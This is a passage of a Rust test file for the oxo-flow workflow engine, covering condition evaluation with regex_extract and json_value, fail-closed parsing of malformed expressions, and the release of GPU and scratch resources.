    let config = HashMap::from([
        ("low".to_string(), toml::Value::Float(92.5)),
        ("high".to_string(), toml::Value::String("92.8".to_string())),
        ("nan".to_string(), toml::Value::Float(f64::NAN)),
    ]);
    let ev = |name: &str, tail: &str| {
        evaluate_condition_with_workdir_and_base_dir(
            &format!("regex_extract('qc.txt', '{name} (\\S+)', 1) {tail}"),
            &config,
            &HashMap::new(),
            Some(dir.path()),
            None,
        )
    };
    // Exactly one of two complementary gates is open.
    assert!(ev("rate", ">= config.low") && !ev("rate", "< config.low"));
    assert!(!ev("rate", ">= config.high") && ev("rate", "< config.high"));
    assert!(ev("rate", "== 92.7") && ev("rate", "> 92") && ev("rate", "!= 92"));
    assert!(ev("small", "< 0.01") && ev("small", ""));
    // A decimal threshold is not cut to 92 for an integer value either.
    assert!(!ev("count", ">= config.low") && ev("count", "< 92.5"));
    assert!(ev("count", "== 92.0"));
    // Integers above 2^53 still compare exactly.
    assert!(ev("big", "> 9007199254740992") && !ev("big", "== 9007199254740992"));
    // What is not a finite number keeps every gate closed.
    assert!(!ev("bad", "> 0") && !ev("bad", "<= 0") && !ev("bad", "!= 0"));
    assert!(!ev("rate", "> config.nan") && !ev("rate", "!= config.nan"));
    assert!(!ev("rate", "< inf"));
}

#[test]
fn regex_extract_review_hardening_cases() {
    // Issue #312 review regressions: quotes, commas and anchors inside
    // pattern arguments; group-0 strictness; quoted numeric group; gz;
    // zero-value truthiness; malformed-call phase semantics.
    use super::process::evaluate_condition_with_workdir_and_base_dir;

    let dir = tempfile::tempdir().unwrap();
    let config = HashMap::new();
    let empty = HashMap::new();
    let ev = |expr: &str, wd: Option<&std::path::Path>| {
        evaluate_condition_with_workdir_and_base_dir(expr, &config, &empty, wd, None)
    };

    // Escaped quotes inside the pattern do not desync the paren scanner
    // (they are regex content, not when-string delimiters).
    std::fs::write(dir.path().join("qc.txt"), "{\"mapped\": 80}\n").unwrap();
    assert!(ev(
        r#"regex_extract('qc.txt', '\"mapped\": (\d+)', 1) == 80"#,
        Some(dir.path())
    ));

    // A comma at depth 0 INSIDE the quoted pattern is one argument.
    std::fs::write(dir.path().join("f.txt"), "mapped: 80, total\n").unwrap();
    assert!(ev(
        r#"regex_extract('f.txt', 'mapped: (\d+), total', 1) == 80"#,
        Some(dir.path())
    ));

    // Group 0 is the WHOLE match — embedded text does not silently fall
    // back to capture group 1.
    std::fs::write(dir.path().join("pure.txt"), "answer: 7\n").unwrap();
    assert!(!ev(
        r#"regex_extract('pure.txt', 'answer: (\d+)') == 7"#,
        Some(dir.path())
    ));

    // A quoted numeric group parses (doc style).
    assert!(ev(
        r#"regex_extract('pure.txt', 'answer: (\d+)', '1') == 7"#,
        Some(dir.path())
    ));

    // Zero-value bare call is falsy (n > 0 boundary pinned).
    std::fs::write(dir.path().join("zero.txt"), "count: 0\n").unwrap();
    assert!(!ev(
        r#"regex_extract('zero.txt', 'count: (\d+)', 1)"#,
        Some(dir.path())
    ));

    // Line-oriented matching: `^` anchors each line under (?m).
    std::fs::write(
        dir.path().join("anchor.txt"),
        "total reads: 100\nmapped: 42\n",
    )
    .unwrap();
    assert!(ev(
        r#"regex_extract('anchor.txt', '^mapped: (\d+)', 1) == 42"#,
        Some(dir.path())
    ));

    // Gzip reports decode like the sibling counting fns.
    let gz_path = dir.path().join("stats.txt.gz");
    let gz_file = std::fs::File::create(&gz_path).unwrap();
    let mut enc = flate2::write::GzEncoder::new(gz_file, flate2::Compression::default());
    std::io::Write::write_all(&mut enc, b"number of records:\t42\n").unwrap();
    enc.finish().unwrap();
    assert!(ev(
        r#"regex_extract('stats.txt.gz', 'number of records:\s+(\d+)', 1) == 42"#,
        Some(dir.path())
    ));

    // Malformed calls defer at plan time (the instance must survive for
    // the execution re-check, never silently pruned) and fail closed at
    // execution time.
    for expr in [
        r#"regex_extract('f.txt', 'p', 1, 'extra') > 0"#, // wrong arity
        r#"regex_extract('f.txt', '(\d+', 1) > 0"#,       // uncompilable pattern
        r#"regex_extract('f.txt', '(\d+)', 'x') > 0"#,    // non-numeric group
    ] {
        assert!(ev(expr, None), "plan time must defer: {expr}");
        assert!(
            !ev(expr, Some(dir.path())),
            "execution must fail closed: {expr}"
        );
    }
}

#[test]
fn json_value_reads_one_field_of_a_json_report() {
    // Issue #1882: a field names one place in the document, whatever the
    // order of the keys — fastp has `total_reads` twice.
    use super::process::evaluate_condition_with_workdir_and_base_dir;

    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("qc.json"),
        r#"{"summary": {"before_filtering": {"total_reads": 100},
                         "after_filtering": {"total_reads": 80, "q30_rate": 0.927}},
            "samples": [{"depth": 31}, {"depth": 7}],
            "by_lane": {"0": 5, "01": 6},
            "a/b": 1, "m~n": 2, "x.y": 3, "": 4, "~1": 8,
            "zero": 0, "minus": -3, "small": 1.5e-3, "text_number": " 42 ",
            "big": 9007199254740993, "i64_max": 9223372036854775807,
            "above_i64": 9223372036854775808, "above_u64": 100000000000000000000,
            "yes": true, "word": "PASS", "nothing": null, "list": [1], "table": {"n": 1}}"#,
    )
    .unwrap();
    let config = HashMap::from([
        ("min_reads".to_string(), toml::Value::Integer(80)),
        ("min_rate".to_string(), toml::Value::Float(0.92)),
    ]);
    let ev = |file: &str, field: &str, tail: &str| {
        evaluate_condition_with_workdir_and_base_dir(
            &format!("json_value('{file}', '{field}') {tail}"),
            &config,
            &HashMap::new(),
            Some(dir.path()),
            None,
        )
    };
    let qc = |field: &str, tail: &str| ev("qc.json", field, tail);

    assert!(qc("summary/before_filtering/total_reads", "== 100"));
    assert!(qc(
        "summary/after_filtering/total_reads",
        ">= config.min_reads"
    ));
    assert!(!qc(
        "summary/after_filtering/total_reads",
        "> config.min_reads"
    ));
    assert!(qc("summary/after_filtering/q30_rate", "> config.min_rate"));
    assert!(qc("small", "< 0.01") && qc("minus", "== -3"));

    // Lists count from 0; a number is a plain key where the value is a table.
    assert!(qc("samples/0/depth", "== 31") && qc("samples/1/depth", "== 7"));
    assert!(!qc("samples/2/depth", ">= 0") && !qc("samples/01/depth", ">= 0"));
    assert!(!qc("samples/-1/depth", ">= 0") && !qc("samples/-/depth", ">= 0"));
    assert!(qc("by_lane/0", "== 5") && qc("by_lane/01", "== 6"));

    // `~1` is a slash and `~0` a tilde, decoded once; a dot is a plain character.
    assert!(qc("a~1b", "== 1") && qc("m~0n", "== 2") && qc("x.y", "== 3"));
    assert!(qc("~01", "== 8"));
    assert!(!qc("a/b", ">= 0"));

    // Without a comparison: true above zero.
    assert!(qc("small", "") && !qc("zero", "") && !qc("minus", ""));

    // Integers compare exactly. One outside i64 closes the gate, as it would
    // have to be rounded.
    assert!(qc("big", "> 9007199254740992") && !qc("big", "== 9007199254740992"));
    assert!(qc("i64_max", "== 9223372036854775807"));
    // A text that is a number is read like a capture of `regex_extract`.
    assert!(qc("text_number", "== 42"));

    // What is not a number, or not there, keeps every gate closed.
    for field in [
        "above_i64",
        "above_u64",
        "yes",
        "word",
        "nothing",
        "list",
        "table",
        "missing",
        "summary/missing/total_reads",
        "zero/deeper",
    ] {
        for tail in ["> 0", "<= 0", "== 0", "!= 0", ""] {
            assert!(!qc(field, tail), "{field} {tail}");
        }
    }
    // Broken JSON, `NaN` (which JSON does not have) and a missing file.
    std::fs::write(dir.path().join("cut.json"), r#"{"auc": 0.9, "n": "#).unwrap();
    std::fs::write(dir.path().join("nan.json"), r#"{"auc": 0.9, "loss": NaN}"#).unwrap();
    std::fs::write(dir.path().join("empty.json"), "").unwrap();
    for file in ["cut.json", "nan.json", "empty.json", "missing.json"] {
        assert!(
            !ev(file, "auc", "> 0") && !ev(file, "auc", "!= 0"),
            "{file}"
        );
    }
}

#[test]
fn json_value_reads_files_like_regex_extract() {
    // Issue #1882: `.gz`, the 16 MiB cap, wildcards, swapped operands,
    // quoting and the plan-time deferral are those of `regex_extract`.
    use super::process::evaluate_condition_with_workdir_and_base_dir;

    let dir = tempfile::tempdir().unwrap();
    let config = HashMap::new();
    let wildcards = HashMap::from([("sample".to_string(), "S1".to_string())]);
    let ev = |expr: &str, wd: Option<&std::path::Path>| {
        evaluate_condition_with_workdir_and_base_dir(expr, &config, &wildcards, wd, None)
    };
    let wd = Some(dir.path());

    let gz = std::fs::File::create(dir.path().join("S1.json.gz")).unwrap();
    let mut enc = flate2::write::GzEncoder::new(gz, flate2::Compression::default());
    std::io::Write::write_all(&mut enc, br#"{"a, b": {"c) || (d": 42}}"#).unwrap();
    enc.finish().unwrap();
    // The field holds a comma, a paren and an operator: all of it is data.
    assert!(ev(
        "json_value('{sample}.json.gz', 'a, b/c) || (d') == 42",
        wd
    ));
    assert!(ev(
        r#"42 == json_value("{sample}.json.gz", "a, b/c) || (d")"#,
        wd
    ));
    assert!(!ev(
        "!(json_value('{sample}.json.gz', 'a, b/c) || (d') == 42)",
        wd
    ));

    let mut large = String::from(r#"{"n": 1, "pad": ""#);
    large.push_str(&"x".repeat(16 * 1024 * 1024));
    large.push_str("\"}");
    std::fs::write(dir.path().join("large.json"), large).unwrap();
    assert!(!ev("json_value('large.json', 'n') == 1", wd));

    // A file that is not there yet defers at plan time, also under `!`.
    assert!(ev("json_value('later.json', 'n') > 0", None));
    assert!(ev("!(json_value('later.json', 'n') > 0)", None));

    // Malformed calls defer at plan time, where W048 reports them, and fail
    // closed at execution time.
    std::fs::write(dir.path().join("n.json"), r#"{"n": 1, "": 1}"#).unwrap();
    for expr in [
        "json_value('n.json') >= 0",
        "json_value('n.json', 'n', 0) >= 0",
        "json_value('n.json', '') >= 0",
        "json_value('n.json', '/n') >= 0",
        "json_value('n.json', 'n~2') >= 0",
        "json_value('n.json', 'n~') >= 0",
    ] {
        assert!(ev(expr, None), "plan time must defer: {expr}");
        assert!(!ev(expr, wd), "execution must fail closed: {expr}");
    }
}

#[test]
fn every_runtime_reader_is_known_to_the_detectors() {
    use super::process::{
        condition_has_runtime_file_atom, condition_has_runtime_reader_atom, is_condition_function,
    };
    for name in [
        "reads_count",
        "wc_lines",
        "file_size",
        "regex_extract",
        "json_value",
    ] {
        let call = format!("config.a && {name}('f', 'x') > 1");
        assert!(condition_has_runtime_reader_atom(&call), "{name}");
        assert!(condition_has_runtime_file_atom(&call), "{name}");
        assert!(is_condition_function(name), "{name}");
    }
    assert!(condition_has_runtime_file_atom("file_exists('f')"));
    assert!(!condition_has_runtime_reader_atom("file_exists('f')"));
    assert!(!condition_has_runtime_file_atom(
        "len(config.json_value) > 1"
    ));
    assert!(is_condition_function("len") && !is_condition_function("jsonvalue"));
}

#[test]
fn unquoted_spans_exclude_quoted_arguments() {
    // The lint layer's E005/W030 scans run on unquoted spans only.
    let spans = super::process::unquoted_spans(
        "config.a > 1 && regex_extract('x.txt', 'config.b = (\\d+)', 1) > 2",
    );
    // One span per unquoted stretch: before the path, between the args,
    // and after the call.
    assert_eq!(spans.len(), 3);
    assert!(spans[0].contains("config.a"));
    assert!(spans[2].contains("> 2"));
    assert!(
        !spans.iter().any(|s| s.contains("config.b")),
        "quoted pattern text stays quoted"
    );
}

#[test]
fn strip_matching_quotes_keeps_cross_style_edge_quotes() {
    // A pattern whose edge characters are the OTHER quote style keeps
    // them — they are regex content.
    assert_eq!(
        super::process::strip_matching_quotes("'regex_content'"),
        "regex_content"
    );
    assert_eq!(
        super::process::strip_matching_quotes("\"(\\d+)\""),
        "(\\d+)"
    );
    // Cross-style: single-quoted arg matching apostrophes, and a
    // double-quoted arg wrapping single-quote content.
    assert_eq!(
        super::process::strip_matching_quotes("\"'(\\d+)'\""),
        "'(\\d+)'"
    );
    assert_eq!(
        super::process::strip_matching_quotes("unquoted"),
        "unquoted"
    );
}

#[test]
fn when_grouped_regex_escaped_parens_are_quote_aware_issue_1622() {
    // Issue #1622: a quote-unaware balanced-paren scan counted a literal
    // `(` inside a quoted regex argument as grouping, mis-stripped the
    // outer parentheses of a grouped expression, and silently evaluated the
    // gate false (the workaround was rewriting `\(` as `\x28`). Parentheses
    // in single- or double-quoted string arguments are data, not grouping.
    use super::process::evaluate_condition_with_workdir_and_base_dir;

    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("flagstat.txt"),
        "100 + 0 in total (QC-passed reads + QC-failed reads)\n\
         100 + 0 mapped (100% : N/A)\n",
    )
    .unwrap();
    std::fs::write(dir.path().join("mapped.txt"), "mapped: 42 )\n").unwrap();
    std::fs::write(dir.path().join("qc.txt"), "{\"mapped\": 80 (100%)\n").unwrap();
    std::fs::write(dir.path().join("trail.txt"), "value 7 \\\n").unwrap();

    let mut config = HashMap::new();
    config.insert("platform".into(), toml::Value::String("illumina".into()));
    config.insert("fallback".into(), toml::Value::Boolean(false));
    config.insert("min_mapped".into(), toml::Value::Integer(50));
    let empty = HashMap::new();
    let ev = |expr: &str| {
        evaluate_condition_with_workdir_and_base_dir(expr, &config, &empty, Some(dir.path()), None)
    };

    // Grouped OR whose FIRST group carries the regex: the escaped `\(` (and
    // the capture group) inside the quoted pattern must not balance the
    // leading grouping paren; before the fix the leading `(` was paired with
    // the final `)` of the second group and the whole gate fell to false.
    let grouped = r"(config.platform == 'illumina' && regex_extract('flagstat.txt', '^(\d+) \+ \d+ mapped \(', 1) > config.min_mapped) || (config.platform == 'nanopore' && config.fallback)";
    assert!(
        ev(grouped),
        "single-quoted escaped literal `(` in first group"
    );
    // Same shape with double-quoted string arguments.
    let grouped_double = r#"(config.platform == "illumina" && regex_extract("flagstat.txt", "^(\d+) \+ \d+ mapped \(", 1) > config.min_mapped) || (config.platform == "nanopore" && config.fallback)"#;
    assert!(
        ev(grouped_double),
        "double-quoted escaped literal `(` in first group"
    );
    // Escaped quotes inside a double-quoted pattern + escaped literal `(`.
    let quoted = r#"(config.platform == 'illumina' && regex_extract('qc.txt', "\"mapped\": ([0-9]+) \(", 1) == 80) || (config.platform == 'nanopore' && config.fallback)"#;
    assert!(
        ev(quoted),
        "escaped quotes and literal paren inside pattern"
    );

    // The issue's grouped shape (outer parentheses around platform branches).
    let issue_shape = r"((config.platform == 'nanopore' && regex_extract('flagstat.txt', '^(\d+) \+ \d+ mapped \(', 1) > 0) || (config.platform == 'illumina' && regex_extract('flagstat.txt', '^(\d+) \+ \d+ mapped \(', 1) > config.min_mapped))";
    assert!(ev(issue_shape), "platform-grouped gate");

    // A literal `\)` inside a quoted pattern must not close the grouping
    // early (which used to leave the group unstripped and fall through the
    // evaluator's default-Yes fallback).
    assert!(!ev(
        r"(config.platform == 'nanopore' && regex_extract('mapped.txt', 'mapped: ([0-9]+) \)', 1) > 0)"
    ));
    assert!(!ev(
        r#"(config.platform == "nanopore" && regex_extract("mapped.txt", "mapped: ([0-9]+) \)", 1) > 0)"#
    ));

    // Escaped backslash before the closing quote (`\\` = literal regex
    // backslash) must still close the quoted argument: a quote after an even
    // run of backslashes is a delimiter, not an escaped quote.
    assert!(ev(r"regex_extract('trail.txt', '([0-9]+) \\', 1) == 7"));
    assert!(!ev(r"regex_extract('trail.txt', '([0-9]+) \\', 1) > 7"));

    // Wildcard-scoped grouped gate (the reported form).
    let mut wildcards = HashMap::new();
    wildcards.insert("platform".to_string(), "illumina".to_string());
    let wildcard_expr = r"((wildcard.platform == 'nanopore' && config.fallback) || (wildcard.platform == 'illumina' && regex_extract('flagstat.txt', '^(\d+) \+ \d+ mapped \(', 1) > config.min_mapped))";
    assert!(evaluate_condition_with_workdir_and_base_dir(
        wildcard_expr,
        &config,
        &wildcards,
        Some(dir.path()),
        None
    ));
}

#[test]
fn when_unbalanced_quotes_fail_closed_issue_1622() {
    // Issue #1622 review: the quote-aware scanners cannot tokenize an
    // expression with an unterminated quote. Reject it as No up front so the
    // evaluator never falls through to its default-Yes verdict (and never
    // lets a true `||` branch short-circuit or `!` flip the malformed
    // expression to yes).
    use super::process::{
        evaluate_condition, evaluate_condition_with_wildcards_and_base_dir,
        evaluate_condition_with_workdir_and_base_dir,
    };

    let mut config = HashMap::new();
    config.insert(
        "mode".to_string(),
        toml::Value::String("illumina".to_string()),
    );
    config.insert("a".to_string(), toml::Value::Boolean(true));
    config.insert("fallback".to_string(), toml::Value::Boolean(false));
    let empty = HashMap::new();
    let dir = tempfile::tempdir().unwrap();

    // Exact repro: unterminated quote inside a parenthesized group used to
    // skip the stripped-group path and fall through to default Yes.
    assert!(!evaluate_condition("(config.mode == 'fast)", &config));
    // Even when the unterminated literal starts with the config value, the
    // malformed expression is false rather than comparison-stripped.
    assert!(!evaluate_condition("(config.mode == 'illumina)", &config));
    // Both wrapper phases reject it as false.
    assert!(!evaluate_condition_with_wildcards_and_base_dir(
        "(config.mode == 'fast)",
        &config,
        &empty,
        None
    ));
    assert!(!evaluate_condition_with_workdir_and_base_dir(
        "(config.mode == 'fast)",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
    // Nested and compound forms: a balanced left operand must not let the
    // malformed branch reach default Yes, short-circuit to Yes via `||`, or
    // flip to Yes through `!`.
    assert!(!evaluate_condition(
        "(config.a && (config.mode == 'fast))",
        &config
    ));
    assert!(!evaluate_condition(
        "config.a || (config.mode == 'fast)",
        &config
    ));
    assert!(!evaluate_condition("!(config.mode == 'fast)", &config));
    assert!(!evaluate_condition(
        "(config.mode == 'illumina) || config.a",
        &config
    ));
    // Unterminated double-quoted strings fail closed the same way.
    assert!(!evaluate_condition(r#"(config.mode == "fast)"#, &config));
    assert!(!evaluate_condition(
        r#"(config.mode == "illumina)"#,
        &config
    ));
}
#[tokio::test]
async fn scratch_creation_failure_releases_pool_reservation() {
    // A rule whose scratch dir cannot be created must release the resource
    // reservation `check_resources` made. Before the fix the reservation
    // leaked, so a later rule needing the same capacity parked forever.
    let workdir = std::env::temp_dir().join(format!("oxo-scratch-leak-{}", std::process::id()));
    let _ = tokio::fs::remove_dir_all(&workdir).await;
    std::fs::create_dir_all(&workdir).unwrap();
    // A FILE at `.oxo-flow` makes `create_dir_all(<workdir>/.oxo-flow/scratch/...)` fail.
    std::fs::write(workdir.join(".oxo-flow"), b"not a directory").unwrap();

    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: workdir.clone(),
        max_threads: Some(1),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);

    let mut failing = make_rule("scratch_fail", "echo hi > out.txt");
    failing.scratch = true;
    let result = executor.execute_rule(&failing, &HashMap::new()).await;
    assert!(
        result.is_err(),
        "scratch dir creation must fail when .oxo-flow is a file: {result:?}"
    );

    // The single pool slot must be free again: a rule asking for it has to
    // run (a leak shows up here as a timeout, not a hang).
    let ok_rule = make_rule("after_leak", "echo ok > out.txt");
    let record = tokio::time::timeout(
        std::time::Duration::from_secs(10),
        executor.execute_rule(&ok_rule, &HashMap::new()),
    )
    .await
    .expect("resource pool leaked: a rule with the whole capacity never ran")
    .unwrap();
    assert_eq!(record.status, JobStatus::Success);

    let _ = tokio::fs::remove_dir_all(&workdir).await;
}

#[tokio::test]
async fn failed_gpu_rule_releases_the_local_gpu_capacity() {
    // Issue #1486 D1: a GPU rule that FAILS must return its pool reservation
    // exactly like a successful one — otherwise the next GPU rule parks
    // forever behind a holder that no longer exists.
    let workdir = std::env::temp_dir().join(format!("oxo-gpu-release-{}", std::process::id()));
    let _ = tokio::fs::remove_dir_all(&workdir).await;
    std::fs::create_dir_all(&workdir).unwrap();

    let executor = LocalExecutor::new(ExecutorConfig {
        max_jobs: 2,
        workdir: workdir.clone(),
        max_threads: Some(4),
        max_memory_mb: Some(4096),
        // Capacity 1: the second GPU rule cannot start while the first
        // holds the pool.
        max_gpus: Some(1),
        ..Default::default()
    });

    let mut failing = make_rule("gpu_fail", "exit 7");
    failing.resources.gpu = Some(1);
    let record = executor
        .execute_rule(&failing, &HashMap::new())
        .await
        .unwrap();
    assert_eq!(record.status, JobStatus::Failed);

    let mut next = make_rule("gpu_next", "echo ok > gpu_next.txt");
    next.resources.gpu = Some(1);
    let record = tokio::time::timeout(
        std::time::Duration::from_secs(10),
        executor.execute_rule(&next, &HashMap::new()),
    )
    .await
    .expect("GPU capacity leaked: the next GPU rule never acquired the pool")
    .unwrap();
    assert_eq!(record.status, JobStatus::Success);

    let _ = tokio::fs::remove_dir_all(&workdir).await;
}

#[tokio::test]
async fn cancellation_release_returns_the_local_gpu_capacity() {
    // Issue #1486 D1: the watchdog-requeue / run-abort path releases a
    // dispatched rule's reservation through `release_resources` without the
    // rule ever completing. A GPU reservation must be returned there too, or
    // every later GPU rule parks behind a cancelled holder forever.
    let workdir = std::env::temp_dir().join(format!("oxo-gpu-cancel-{}", std::process::id()));
    let _ = tokio::fs::remove_dir_all(&workdir).await;
    std::fs::create_dir_all(&workdir).unwrap();

    let executor = LocalExecutor::new(ExecutorConfig {
        max_jobs: 2,
        workdir: workdir.clone(),
        max_threads: Some(4),
        max_memory_mb: Some(4096),
        max_gpus: Some(1),
        ..Default::default()
    });

    let mut cancelled = make_rule("watchdog_requeued", "echo first > first.txt");
    cancelled.resources.gpu = Some(1);
    // Acquire the pool exactly as a dispatched rule would.
    executor.check_resources(&cancelled).await.unwrap();

    let mut next = make_rule("after_requeue", "echo second > second.txt");
    next.resources.gpu = Some(1);
    assert!(
        tokio::time::timeout(
            std::time::Duration::from_millis(200),
            executor.check_resources(&next)
        )
        .await
        .is_err(),
        "the second GPU rule must park while the first holds the only unit"
    );

    // The watchdog requeue / cancel path calls exactly this release.
    executor.release_resources(&cancelled).await;
    tokio::time::timeout(
        std::time::Duration::from_secs(10),
        executor.check_resources(&next),
    )
    .await
    .expect("cancellation must release the GPU capacity: the next GPU rule never acquired")
    .unwrap();
    executor.release_resources(&next).await;

    let _ = tokio::fs::remove_dir_all(&workdir).await;
}

#[test]
fn copy_tree_atomic_replaces_existing_non_empty_directory() {
    // `rename(2)` returns ENOTEMPTY for a non-empty destination directory:
    // a scratch rule with a directory output failed on its second run, and a
    // cached directory output could never be restored.
    let dir = std::env::temp_dir().join(format!("oxo-cta-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let src = dir.join("src");
    let dest = dir.join("dest");
    std::fs::create_dir_all(&src).unwrap();
    std::fs::create_dir_all(&dest).unwrap();
    std::fs::write(src.join("new.txt"), "new").unwrap();
    std::fs::write(dest.join("old.txt"), "old").unwrap();

    copy_tree_atomic(&src, &dest).unwrap();

    assert!(dest.join("new.txt").exists(), "new tree must land at dest");
    assert!(
        !dest.join("old.txt").exists(),
        "stale destination content must be replaced, not merged"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

/// `[engine] tmp_dir` (issue #907): the configured scratch directory is
/// injected as TMPDIR/TMP/TEMP into the rule shell, so a tool reading the
/// POSIX/legacy temp convention writes there instead of the system default.
#[tokio::test]
async fn tmp_dir_env_reaches_rule_shell() {
    let workdir = std::env::temp_dir().join(format!("oxo-tmpdir-test-{}", std::process::id()));
    let _ = tokio::fs::remove_dir_all(&workdir).await;
    std::fs::create_dir_all(&workdir).unwrap();
    let scratch = workdir.join("scratch");
    let config = ExecutorConfig {
        dry_run: false,
        workdir: workdir.clone(),
        tmp_dir: Some(scratch.clone()),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = make_rule(
        "tmpdir_probe",
        "echo \"TMPDIR=$TMPDIR TMP=$TMP TEMP=$TEMP\" > envdump.txt",
    );

    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    let dump = std::fs::read_to_string(workdir.join("envdump.txt")).unwrap();
    let expected = scratch.display().to_string();
    for var in ["TMPDIR", "TMP", "TEMP"] {
        assert!(
            dump.contains(&format!("{var}={expected}")),
            "{var} must point at the configured scratch dir: {dump}"
        );
    }

    let _ = tokio::fs::remove_dir_all(&workdir).await;
}

/// Without `[engine] tmp_dir` no TMPDIR/TMP/TEMP keys are injected (issue
/// #907). Since #1108 rule shells run under a cleared-environment allowlist,
/// so an ambient `TMPDIR` is not passed through either — all three read
/// unset when nothing is configured.
#[tokio::test]
async fn tmp_dir_absent_injects_no_temp_vars() {
    let workdir = std::env::temp_dir().join(format!("oxo-tmpdir-off-{}", std::process::id()));
    let _ = tokio::fs::remove_dir_all(&workdir).await;
    std::fs::create_dir_all(&workdir).unwrap();
    let config = ExecutorConfig {
        dry_run: false,
        workdir: workdir.clone(),
        tmp_dir: None,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = make_rule(
        "tmpdir_absent",
        "echo \"TMPDIR=${TMPDIR-unset} TMP=${TMP-unset} TEMP=${TEMP-unset}\" > envdump.txt",
    );

    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    let dump = std::fs::read_to_string(workdir.join("envdump.txt")).unwrap();
    // #1108: the ambient environment is cleared and only the allowlist is
    // re-admitted, so even an ambient TMPDIR (macOS/libc sets one) must NOT
    // reach the shell.
    for var in ["TMPDIR", "TMP", "TEMP"] {
        assert!(
            dump.contains(&format!("{var}=unset")),
            "{var} must not be injected when tmp_dir is unset: {dump}"
        );
    }

    let _ = tokio::fs::remove_dir_all(&workdir).await;
}

#[test]
fn condition_statically_disabled_accepts_config_only_braced_forms() {
    let mut off = HashMap::new();
    off.insert("run_qc".to_string(), toml::Value::Boolean(false));
    let mut on = HashMap::new();
    on.insert("run_qc".to_string(), toml::Value::Boolean(true));
    let mut mode_a = HashMap::new();
    mode_a.insert("mode".to_string(), toml::Value::String("a".to_string()));

    // Braced and bare config-only conditions qualify for the static probe.
    assert!(condition_statically_disabled("{config.run_qc}", &off, None));
    assert!(!condition_statically_disabled("{config.run_qc}", &on, None));
    assert!(condition_statically_disabled("config.run_qc", &off, None));
    assert!(condition_statically_disabled(
        "{config.mode} == 'b'",
        &mode_a,
        None
    ));
    assert!(!condition_statically_disabled(
        "{ config.mode } == 'a'",
        &mode_a,
        None
    ));
    // The same config-only gate in a compound expression still decides.
    assert!(condition_statically_disabled(
        "{config.run_qc} && config.mode == 'a'",
        &off,
        None
    ));
}

#[test]
fn condition_statically_disabled_never_fires_on_per_instance_placeholders() {
    let dir = tempfile::tempdir().unwrap();
    let config = HashMap::new();
    // Per-instance placeholders expand per combo at run time: a missing
    // file at the literal template path must not read as "statically off".
    for when in [
        "file_exists('{sample}.flag')",
        "file_exists('{values.x}.flag')",
        "file_exists('{input_group.g}.flag')",
        "wildcard.k == 'v'",
        "file_exists('{meta.flag}')",
    ] {
        assert!(
            !condition_statically_disabled(when, &config, Some(dir.path())),
            "{when:?} must stay live (per-instance placeholder)"
        );
    }
    // Control: a literal path that is genuinely absent is statically off.
    assert!(condition_statically_disabled(
        "file_exists('nope.flag')",
        &config,
        Some(dir.path())
    ));
}

#[test]
fn evaluate_condition_comparison_operands_are_symmetric_and_fail_closed() {
    use super::process::{evaluate_condition_verdict_for_test, evaluate_condition_with_wildcards};

    // Issue #1717: comparison operands are decoded symmetrically (config /
    // wildcard references on either side, quoted literals unwrapped, bare
    // literals raw) and an undecidable comparison fails closed instead of
    // reaching the old default-true fallback.
    let config: HashMap<String, toml::Value> = HashMap::from([
        ("flag".to_string(), toml::Value::Boolean(true)),
        ("off".to_string(), toml::Value::Boolean(false)),
        ("a".to_string(), toml::Value::String("x".to_string())),
        ("b".to_string(), toml::Value::String("y".to_string())),
        ("mode".to_string(), toml::Value::String("x".to_string())),
        ("n".to_string(), toml::Value::Integer(4)),
        ("m".to_string(), toml::Value::Integer(4)),
        ("threshold".to_string(), toml::Value::Float(1e-5)),
        (
            "sets".to_string(),
            toml::Value::Array(vec![
                toml::Value::String("a".to_string()),
                toml::Value::String("b".to_string()),
            ]),
        ),
    ]);
    let mut combo = HashMap::new();
    combo.insert("k".to_string(), "b".to_string());

    let cases: [(&str, bool); 36] = [
        // Literal on the left, config reference on the right.
        ("true == {config.off}", false),
        ("false == {config.off}", true),
        ("'none' == {config.a}", false),
        ("'x' == {config.a}", true),
        ("'y' == {config.mode}", false),
        ("{config.flag} == false", false),
        ("{config.threshold} < 0.001", true),
        // Config vs config: typed, missing decides false for every operator.
        ("{config.a} != {config.b}", true),
        ("{config.a} == {config.b}", false),
        ("{config.a} == {config.a}", true),
        ("{config.n} == {config.m}", true),
        ("{config.n} < {config.m}", false),
        ("{config.flag} == {config.flag}", true),
        ("{config.flag} == {config.off}", false),
        ("{config.missing} != {config.a}", false),
        ("{config.missing} == {config.a}", false),
        ("{config.a} == {config.n}", false),
        // Function atoms on the right swap into their canonical position.
        ("2 == len({config.a})", false),
        ("1 == len({config.a})", true),
        ("13 != len(config.a)", true),
        // Non-numeric / lengthless len(...) comparisons fail closed.
        ("len(config.flag) != 'few'", false),
        ("len(config.flag) == 'few'", false),
        ("len(config.sets) != 'few'", false),
        // Compose with && and tolerate brace whitespace.
        ("{config.mode} == 'x' && {config.flag} == true", true),
        ("{ config.off } == false", true),
        // Wildcard on either side; unbound decides false for every operator.
        ("'b' == {wildcard.k}", true),
        ("wildcard.k == 'b'", true),
        ("{wildcard.k} == 'b'", true),
        ("'b' == {wildcard.missing}", false),
        ("{wildcard.missing} != {wildcard.k}", false),
        // Undecidable / unknown shapes fail closed.
        ("file_exists('nonexistent') != ''", false),
        ("params_mode == 1", false),
        ("foo", false),
        // Quoted text is data: placeholders inside quotes are never resolved.
        ("'{config.mode}' == '{config.mode}'", true),
        ("'{config.mode}' == 'x'", false),
        // A still-unexpanded placeholder keeps the gate conservatively live.
        ("{sample} != ''", true),
    ];
    for (expr, expected) in cases {
        assert_eq!(
            evaluate_condition_with_wildcards(expr, &config, &combo),
            expected,
            "condition verdict mismatch for: {expr}"
        );
    }

    // A deferred wildcard on either side yields the Deferred verdict (not a
    // decided Yes) so plan-time filtering never prunes the instance.
    let deferred: std::collections::HashSet<String> =
        std::collections::HashSet::from(["s".to_string()]);
    assert_eq!(
